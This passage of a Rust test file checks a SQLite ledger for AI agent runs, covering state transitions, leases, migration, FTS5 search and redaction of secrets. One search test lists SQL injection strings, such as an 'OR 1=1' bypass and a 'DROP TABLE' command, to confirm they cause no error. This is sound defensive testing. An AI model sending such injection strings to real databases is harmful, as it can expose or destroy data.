        LaufErgebnis::Angewendet { revision: 1, .. }
    ));
    assert_eq!(speicher.zustand(&run_id).unwrap().zustand, "starting");
    assert_eq!(speicher.ereignisse(&run_id).unwrap().len(), 1);
    assert_eq!(speicher.uebergaenge(&run_id).unwrap().len(), 1);
}

#[test]
fn uebergang_mit_ereignis_verboten_schreibt_nichts() {
    let (_verzeichnis, speicher) = neuer_speicher();
    let run_id = run(RUN);
    speicher.anlegen(&run_id).unwrap();
    let lease = speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
    let ergebnis = speicher.uebergang_mit_ereignis(
        &run_id,
        "running",
        0,
        lease.epoche,
        "owner-a",
        &ereignis_gestartet(),
    );
    assert!(matches!(
        ergebnis,
        Err(LaufFehler::Zustand(
            ZustandsFehler::VerbotenerUebergang { .. }
        ))
    ));
    assert_eq!(speicher.zustand(&run_id).unwrap().zustand, "queued");
    assert!(speicher.ereignisse(&run_id).unwrap().is_empty());
    assert!(speicher.uebergaenge(&run_id).unwrap().is_empty());
}

#[test]
fn uebergang_mit_ereignis_ist_idempotent() {
    let (_verzeichnis, speicher) = neuer_speicher();
    let run_id = run(RUN);
    speicher.anlegen(&run_id).unwrap();
    let lease = speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
    speicher
        .uebergang_mit_ereignis(
            &run_id,
            "starting",
            0,
            lease.epoche,
            "owner-a",
            &ereignis_gestartet(),
        )
        .unwrap();
    let ergebnis = speicher
        .uebergang_mit_ereignis(
            &run_id,
            "starting",
            0,
            lease.epoche,
            "owner-a",
            &ereignis_gestartet(),
        )
        .unwrap();
    assert!(matches!(
        ergebnis,
        LaufErgebnis::BereitsAusgefuehrt { revision: 1 }
    ));
    assert_eq!(speicher.ereignisse(&run_id).unwrap().len(), 1);
    assert_eq!(speicher.uebergaenge(&run_id).unwrap().len(), 1);
}

#[test]
fn lease_nehmen_fehlender_lauf_schlaegt_fehl() {
    let (_verzeichnis, speicher) = neuer_speicher();
    assert!(matches!(
        speicher.lease_nehmen(&run(RUN), "owner-a", 60_000),
        Err(ZustandsFehler::LaufFehlt { .. })
    ));
}

#[test]
fn uebergang_fehlender_lauf_schlaegt_fehl() {
    let (_verzeichnis, speicher) = neuer_speicher();
    assert!(matches!(
        speicher.uebergang(&run(RUN), "starting", 0, 0, "owner-a"),
        Err(ZustandsFehler::LaufFehlt { .. })
    ));
}

#[test]
#[cfg(not(windows))]
fn neuere_datenbank_wird_abgelehnt() {
    let verzeichnis = tempfile::tempdir().unwrap();
    let pfad = verzeichnis.path().join("ledger.sqlite");
    {
        let speicher = SqliteLedger::oeffnen(&pfad).unwrap();
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute_batch(&format!("PRAGMA user_version = {};", SCHEMA_VERSION + 1))
            .unwrap();
    }
    assert!(matches!(
        SqliteLedger::oeffnen(&pfad),
        Err(LedgerFehler::ZuNeueDatenbank { .. })
    ));
}

#[test]
#[cfg(not(windows))]
fn nur_lesen_oeffnet_bestehende_datenbank_und_legt_nichts_an() {
    let (verzeichnis, speicher) = neuer_speicher();
    let pfad = verzeichnis.path().join("ledger.sqlite");
    let run_id = run(RUN);
    fuelle(&speicher, &run_id);

    let leser = SqliteLedger::oeffnen_nur_lesen(&pfad).expect("lesend oeffnen");
    assert_eq!(leser.ereignisse(&run_id).expect("Ereignisse").len(), 3);
    assert!(pfad.is_file());
}

#[test]
#[cfg(not(windows))]
fn nur_lesen_ohne_datei_meldet_fehlen() {
    let verzeichnis = tempfile::tempdir().unwrap();
    let pfad = verzeichnis.path().join("ledger.sqlite");
    assert!(matches!(
        SqliteLedger::oeffnen_nur_lesen(&pfad),
        Err(LedgerFehler::Fehlt { .. })
    ));
}

fn test_task_ereignis(ts: &str, prompt: &str) -> NeuesEreignis {
    NeuesEreignis {
        schema_version: 0,
        ts: ts.to_owned(),
        actor_id: "user".to_owned(),
        payload: Payload::TaskSubmitted(kalnor_protocol::ereignis::AuftragEingereicht {
            prompt: prompt.to_owned(),
            parent_run_id: None,
            access: None,
        }),
    }
}

fn test_start_ereignis(ts: &str, backend: &str, model: &str, cwd: &str) -> NeuesEreignis {
    NeuesEreignis {
        schema_version: 0,
        ts: ts.to_owned(),
        actor_id: "runner".to_owned(),
        payload: Payload::RunStarted(LaufGestartet {
            backend: backend.to_owned(),
            session_id: Wert::Bekannt("sess_1".to_owned()),
            model: Wert::Bekannt(model.to_owned()),
            cwd: Wert::Bekannt(cwd.to_owned()),
            server: None,
            server_kind: None,
            reasoning: None,
            mcp: None,
            mcp_write: None,
            allow_risk: None,
            skills: None,
            workcopy_id: None,
            effort: None,
        }),
    }
}

fn test_antwort_ereignis(ts: &str, text: &str) -> NeuesEreignis {
    NeuesEreignis {
        schema_version: 0,
        ts: ts.to_owned(),
        actor_id: "assistant".to_owned(),
        payload: Payload::AssistantText(AssistentText {
            text: text.to_owned(),
            partial: None,
        }),
    }
}

#[test]
fn fts5_suche_findet_task_antwort_tool_fehler_und_run_id() {
    let (_verz, speicher) = neuer_speicher();
    let rid = run(RUN);
    speicher.anlegen(&rid).unwrap();
    speicher
        .anhaengen(
            &rid,
            &test_task_ereignis(
                "2026-11-10T08:00:00.000Z",
                "Konfiguriere ReverseProxy fuer Homelab",
            ),
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid,
            &test_start_ereignis(
                "2026-11-10T08:00:01.000Z",
                "claude",
                "claude-haiku-5-5",
                "/home/user/dev/homelab",
            ),
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid,
            &NeuesEreignis {
                schema_version: 0,
                ts: "2026-11-10T08:00:02.000Z".to_owned(),
                actor_id: "assistant".to_owned(),
                payload: Payload::ToolCall(kalnor_protocol::ereignis::WerkzeugAufruf {
                    call_id: "c1".to_owned(),
                    name: "read_file".to_owned(),
                    input: serde_json::json!({
                        "path": "/etc/caddy/Caddyfile",
                        "content": "irrelevant_huge_content_should_not_index"
                    }),
                }),
            },
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid,
            &NeuesEreignis {
                schema_version: 0,
                ts: "2026-11-10T08:00:03.000Z".to_owned(),
                actor_id: "tool".to_owned(),
                payload: Payload::ToolResult(kalnor_protocol::ereignis::WerkzeugErgebnis {
                    call_id: "c1".to_owned(),
                    output: "PermissionDeniedError beim Lesen der Zertifikate".to_owned(),
                    is_error: Wert::Bekannt(true),
                    exit_code: Wert::Bekannt(1),
                    images: Vec::new(),
                }),
            },
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid,
            &test_antwort_ereignis(
                "2026-11-10T08:00:04.000Z",
                "Die TLS-Erneuerung ueber ACME laeuft stabil.",
            ),
        )
        .unwrap();

    // Task-Treffer
    let hits = speicher.suche(&SuchAnfrage::neu("ReverseProxy")).unwrap();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].run_id, RUN);
    assert_eq!(hits[0].matched_field, "task");
    assert!(hits[0].snippet.contains('«'));
    assert!(hits[0].rank_score >= 0);

    // Assistant-Treffer
    let hits = speicher.suche(&SuchAnfrage::neu("ACME")).unwrap();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].matched_field, "assistant_text");

    // Tool-Ziel-Treffer (Dateipfad indexiert, aber nicht `content`)
    let hits = speicher.suche(&SuchAnfrage::neu("Caddyfile")).unwrap();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].matched_field, "tool_text");
    let kein_content = speicher
        .suche(&SuchAnfrage::neu(
            "irrelevant_huge_content_should_not_index",
        ))
        .unwrap();
    assert!(kein_content.is_empty());

    // Tool-Fehler-Treffer
    let hits = speicher
        .suche(&SuchAnfrage::neu("PermissionDeniedError"))
        .unwrap();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].matched_field, "error_text");

    // Run-ID-Praefix-Treffer
    let hits = speicher.suche(&SuchAnfrage::neu("run_aaaaaaaa")).unwrap();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].run_id, RUN);

    // Spaltenuebergreifende UND-Suche (Task + Antwort)
    let hits = speicher.suche(&SuchAnfrage::neu("Homelab ACME")).unwrap();
    assert_eq!(hits.len(), 1);
}

#[test]
fn fts5_suche_ranking_bevorzugt_task_vor_antwort() {
    let (_verz, speicher) = neuer_speicher();
    let rid_antwort = run(RUN);
    let rid_task = run(RUN_B);
    // Drei Rausch-Laeufe fuer echt positiven BM25-IDF (n < N/2)
    for id in [
        "run_cccccccccccccccccccccccccccccccc",
        "run_dddddddddddddddddddddddddddddddd",
        "run_eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee",
    ] {
        let rid_rausch = run(id);
        speicher.anlegen(&rid_rausch).unwrap();
        speicher
            .anhaengen(
                &rid_rausch,
                &test_task_ereignis("2026-11-10T07:00:00.000Z", "Ganz anderes Thema"),
            )
            .unwrap();
        speicher
            .anhaengen(
                &rid_rausch,
                &test_start_ereignis("2026-11-10T07:00:01.000Z", "claude", "m", "/proj"),
            )
            .unwrap();
    }

    speicher.anlegen(&rid_antwort).unwrap();
    speicher
        .anhaengen(
            &rid_antwort,
            &test_task_ereignis("2026-11-10T09:00:00.000Z", "Allgemeine Frage"),
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid_antwort,
            &test_start_ereignis("2026-11-10T09:00:01.000Z", "claude", "m", "/proj"),
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid_antwort,
            &test_antwort_ereignis(
                "2026-11-10T09:00:02.000Z",
                "Hier erwaehnen wir kurz Datenbankmigration als Beispiel.",
            ),
        )
        .unwrap();

    speicher.anlegen(&rid_task).unwrap();
    speicher
        .anhaengen(
            &rid_task,
            &test_task_ereignis(
                "2026-11-10T08:00:00.000Z",
                "Datenbankmigration fuer SQLite FTS5 planen",
            ),
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid_task,
            &test_start_ereignis("2026-11-10T08:00:01.000Z", "claude", "m", "/proj"),
        )
        .unwrap();

    let hits = speicher
        .suche(&SuchAnfrage::neu("Datenbankmigration"))
        .unwrap();
    assert_eq!(hits.len(), 2);
    assert_eq!(hits[0].run_id, RUN_B);
    assert!(hits[0].rank_score > hits[1].rank_score);
    assert!(hits[0].rank_score > 0);
}

#[test]
fn fts5_suche_filtert_backend_projekt_und_limit() {
    let (_verz, speicher) = neuer_speicher();
    let rid_a = run(RUN);
    let rid_b = run(RUN_B);

    speicher.anlegen(&rid_a).unwrap();
    speicher
        .anhaengen(
            &rid_a,
            &test_task_ereignis("2026-11-10T10:00:00.000Z", "Docker Compose pruefen"),
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid_a,
            &test_start_ereignis(
                "2026-11-10T10:00:01.000Z",
                "lokal",
                "qwen3:8b",
                "/home/user/dev/alpha",
            ),
        )
        .unwrap();

    speicher.anlegen(&rid_b).unwrap();
    speicher
        .anhaengen(
            &rid_b,
            &test_task_ereignis("2026-11-10T11:00:00.000Z", "Docker Compose bauen"),
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid_b,
            &test_start_ereignis(
                "2026-11-10T11:00:01.000Z",
                "codex",
                "gpt-5",
                "/home/user/dev/beta",
            ),
        )
        .unwrap();

    // Backend-Filter mit Normalisierung lokal -> local
    let local_hits = speicher
        .suche(&SuchAnfrage {
            query: "Docker".to_owned(),
            limit: 10,
            backend: Some("local".to_owned()),
            projekt: None,
        })
        .unwrap();
    assert_eq!(local_hits.len(), 1);
    assert_eq!(local_hits[0].run_id, RUN);
    assert_eq!(local_hits[0].backend, "local");

    // Projekt-Filter
    let beta_hits = speicher
        .suche(&SuchAnfrage {
            query: "Docker".to_owned(),
            limit: 10,
            backend: None,
            projekt: Some("beta".to_owned()),
        })
        .unwrap();
    assert_eq!(beta_hits.len(), 1);
    assert_eq!(beta_hits[0].run_id, RUN_B);

    // Limit
    let limit_hits = speicher
        .suche(&SuchAnfrage {
            query: "Docker".to_owned(),
            limit: 1,
            backend: None,
            projekt: None,
        })
        .unwrap();
    assert_eq!(limit_hits.len(), 1);
}

#[test]
fn fts5_suche_unicode_umlaute_metazeichen_und_ueberlaenge() {
    let (_verz, speicher) = neuer_speicher();
    let rid = run(RUN);
    speicher.anlegen(&rid).unwrap();
    speicher
        .anhaengen(
            &rid,
            &test_task_ereignis(
                "2026-11-10T12:00:00.000Z",
                "Änderung der Übersicht in der Straße mit Größe und 日本語",
            ),
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid,
            &test_start_ereignis("2026-11-10T12:00:01.000Z", "claude", "m", "/proj"),
        )
        .unwrap();

    for q in [
        "Änderung",
        "änderung",
        "Übersicht",
        "übersicht",
        "Straße",
        "Größe",
        "日本語",
    ] {
        let hits = speicher.suche(&SuchAnfrage::neu(q)).unwrap();
        assert_eq!(hits.len(), 1, "erwarteter Treffer fuer {q}");
    }

    // Gefaehrliche FTS5-Metazeichen und SQL-Injection-Versuche duerfen nie fehlschlagen
    for boese in [
        "",
        "   \t\n ",
        "\"\"\"",
        "*** --- () {} ^ : +",
        "foo\" OR 1=1 --",
        "Änderung\" OR 1=1 --",
        "NEAR(Änderung Übersicht, 5)",
        "task:Änderung*",
        "-Änderung",
        "'; DROP TABLE ereignis; --",
        &"wort ".repeat(2_000),
        &"z".repeat(5_000),
    ] {
        let ergebnis = speicher.suche(&SuchAnfrage::neu(boese));
        assert!(
            ergebnis.is_ok(),
            "Query '{boese}' darf keinen Fehler werfen"
        );
    }
    // Tabelle ereignis ist unversehrt
    assert_eq!(speicher.ereignisse(&rid).unwrap().len(), 2);
}

#[test]
fn fts5_live_schwaerzung_indexiert_keine_geheimnisse() {
    let (_verz, speicher) = neuer_speicher();
    let rid = run(RUN);
    let geheimnis = "ghp_abcdefghijklmnopqrstuvwxyz1234567890";
    speicher.anlegen(&rid).unwrap();
    speicher
        .anhaengen(
            &rid,
            &test_task_ereignis(
                "2026-11-10T13:00:00.000Z",
                &format!("Pruefe Token {geheimnis} im Webhook"),
            ),
        )
        .unwrap();
    speicher
        .anhaengen(
            &rid,
            &test_start_ereignis("2026-11-10T13:00:01.000Z", "claude", "m", "/proj"),
        )
        .unwrap();

    // Geheimnis selbst darf im FTS5-Index nicht auffindbar sein
    let leak = speicher.suche(&SuchAnfrage::neu(geheimnis)).unwrap();
    assert!(leak.is_empty());

    // Umgebender Text ist auffindbar, aber im Snippet geschwaerzt
    let hits = speicher.suche(&SuchAnfrage::neu("Webhook")).unwrap();
    assert_eq!(hits.len(), 1);
    assert!(!hits[0].snippet.contains(geheimnis));
    assert!(!hits[0].task_preview.contains(geheimnis));
    assert!(hits[0].task_preview.contains("[geschwärzt:"));
}

#[test]
#[cfg(not(windows))]
fn fts5_migration_v1_zu_v2_mit_backfill_geheimnisschutz_und_nur_lesen_fallback() {
    let verzeichnis = tempfile::tempdir().unwrap();
    let pfad = verzeichnis.path().join("ledger.sqlite");
    let rid_normal = run(RUN);
    let rid_quota = run(RUN_B);
    let alt_geheimnis = "sk-ant-api03-legacy1234567890abcdef1234567890";

    // 1. Rohe v1-Datenbank ohne FTS5-Tabellen anlegen (inkl. altem ungeschwaerztem Ereignis)
    {
        let conn = Connection::open(&pfad).unwrap();
        conn.execute_batch(SCHEMA).unwrap();
        conn.execute_batch("PRAGMA user_version = 1;").unwrap();
        conn.execute(
            "INSERT INTO lauf (run_id, zustand, revision, epoche, lease_owner, lease_bis_ms)
             VALUES (?1, 'succeeded', 1, 1, NULL, 0)",
            params![rid_normal.as_str()],
        )
        .unwrap();

        let e0 = serde_json::json!({
            "schema_version": 0,
            "run_id": rid_normal.as_str(),
            "seq": 0,
            "ts": "2026-10-01T10:00:00.000Z",
            "type": "task_submitted",
            "actor_id": "user",
            "payload": {
                "prompt": format!("Altauftrag Migrationsprüfung mit {alt_geheimnis}")
            },
            "prev_hash": GENESIS_HASH,
        });
        let e1 = serde_json::json!({
            "schema_version": 0,
            "run_id": rid_normal.as_str(),
            "seq": 1,
            "ts": "2026-10-01T10:00:01.000Z",
            "type": "run_started",
            "actor_id": "runner",
            "payload": {
                "backend": "claude",
                "session_id": "s1",
                "model": "claude-haiku-5-5",
                "cwd": "/home/user/dev/altprojekt"
            },
            "prev_hash": GENESIS_HASH,
        });
        let e_quota = serde_json::json!({
            "schema_version": 0,
            "run_id": rid_quota.as_str(),
            "seq": 0,
            "ts": "2026-10-01T10:05:00.000Z",
            "type": "quota_observed",
            "actor_id": "system",
            "payload": {
                "backend": "claude",
                "kind": "window",
                "values": {"remaining": 100},
                "source": "api",
                "observed_at": 1700000000
            },
            "prev_hash": GENESIS_HASH,
        });
        for (rid, seq, val) in [
            (rid_normal.as_str(), 0_i64, e0),
            (rid_normal.as_str(), 1_i64, e1),
            (rid_quota.as_str(), 0_i64, e_quota),
        ] {
            conn.execute(
                "INSERT INTO ereignis (run_id, seq, kanonisch) VALUES (?1, ?2, ?3)",
                params![rid, seq, kanonisch(&val).unwrap()],
            )
            .unwrap();
        }
    }

    // 2. Nur-lesen auf v1-DB: kein Schreibzugriff, aber schreibfreier Fallback funktioniert
    {
        let leser = SqliteLedger::oeffnen_nur_lesen(&pfad).unwrap();
        assert!(!leser.hat_suchindex().unwrap());
        let fallback_hits = leser.suche(&SuchAnfrage::neu("Migrationsprüfung")).unwrap();
        assert_eq!(fallback_hits.len(), 1);
        assert_eq!(fallback_hits[0].run_id, RUN);
        assert!(!fallback_hits[0].snippet.contains(alt_geheimnis));
        assert!(
            leser
                .suche(&SuchAnfrage::neu(alt_geheimnis))
                .unwrap()
                .is_empty()
        );
    }

    // 3. Regulaeres Oeffnen migriert v1 -> v2 + Backfill
    let migriert = SqliteLedger::oeffnen(&pfad).unwrap();
    assert!(migriert.hat_suchindex().unwrap());
    let version: i64 = migriert
        .verbindung
        .lock()
        .unwrap()
        .query_row("PRAGMA user_version", [], |z| z.get(0))
        .unwrap();
    assert_eq!(version, SCHEMA_VERSION);

    let hits = migriert
        .suche(&SuchAnfrage::neu("Migrationsprüfung"))
        .unwrap();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].run_id, RUN);
    assert_eq!(hits[0].backend, "claude");
    assert_eq!(hits[0].cwd, "/home/user/dev/altprojekt");
    assert_eq!(hits[0].state, "succeeded");
    assert!(!hits[0].snippet.contains(alt_geheimnis));
    assert!(hits[0].task_preview.contains("[geschwärzt:"));

    // Altbestand-Geheimnis wurde beim Backfill geschwaerzt und ist nicht im FTS5-Index
    assert!(
        migriert
            .suche(&SuchAnfrage::neu(alt_geheimnis))
            .unwrap()
            .is_empty()
    );
    // System-Kontingentlauf wurde nicht indexiert
    assert!(
        migriert
            .suche(&SuchAnfrage::neu(rid_quota.as_str()))
            .unwrap()
            .is_empty()
    );
}

#[test]
fn lauf_max_seqs_und_beziehungs_ereignisse_liefern_exakte_daten() {
    let (_dir, ledger) = neuer_speicher();

    assert!(ledger.lauf_max_seqs().unwrap().is_empty());
    assert!(ledger.beziehungs_ereignisse().unwrap().is_empty());

    let rid1 = RunId::parse("run_11111111111111111111111111111111").unwrap();
    let rid2 = RunId::parse("run_22222222222222222222222222222222").unwrap();
    ledger.anlegen(&rid1).unwrap();
    ledger.anlegen(&rid2).unwrap();

    let ts0 = "2026-10-01T10:00:00.000Z";
    ledger
        .anhaengen(&rid1, &test_task_ereignis(ts0, "erste aufgabe"))
        .unwrap();
    ledger
        .anhaengen(
            &rid1,
            &test_start_ereignis(ts0, "claude", "claude-haiku-5-5", "/tmp/p1"),
        )
        .unwrap();
    ledger
        .anhaengen(
            &rid1,
            &test_antwort_ereignis(ts0, "{\"type\":\"task_submitted\"} nur text"),
        )
        .unwrap();
    ledger
        .anhaengen(
            &rid2,
            &NeuesEreignis {
                schema_version: 0,
                ts: "2026-10-01T10:01:00.000Z".to_owned(),
                actor_id: "cli".to_owned(),
                payload: Payload::TaskSubmitted(kalnor_protocol::ereignis::AuftragEingereicht {
                    prompt: "folge".to_owned(),
                    parent_run_id: Some(rid1.as_str().to_owned()),
                    access: None,
                }),
            },
        )
        .unwrap();

    let seqs = ledger.lauf_max_seqs().unwrap();
    assert_eq!(seqs.get(rid1.as_str()), Some(&2));
    assert_eq!(seqs.get(rid2.as_str()), Some(&0));

    // Nach weiterem Event steigt max_seq nur fuer rid2
    ledger
        .anhaengen(
            &rid2,
            &test_antwort_ereignis("2026-10-01T10:02:00.000Z", "ok"),
        )
        .unwrap();
    let seqs2 = ledger.lauf_max_seqs().unwrap();
    assert_eq!(seqs2.get(rid1.as_str()), Some(&2));
    assert_eq!(seqs2.get(rid2.as_str()), Some(&1));

    // beziehungs_ereignisse liefert genau die 3 TaskSubmitted/RunStarted-Events
    // (AssistantText mit fake JSON wird ignoriert)
    let bez = ledger.beziehungs_ereignisse().unwrap();
    assert_eq!(bez.len(), 3);
    assert!(bez.iter().all(|e| matches!(
        e.payload,
        Payload::TaskSubmitted(_) | Payload::RunStarted(_)
    )));
}
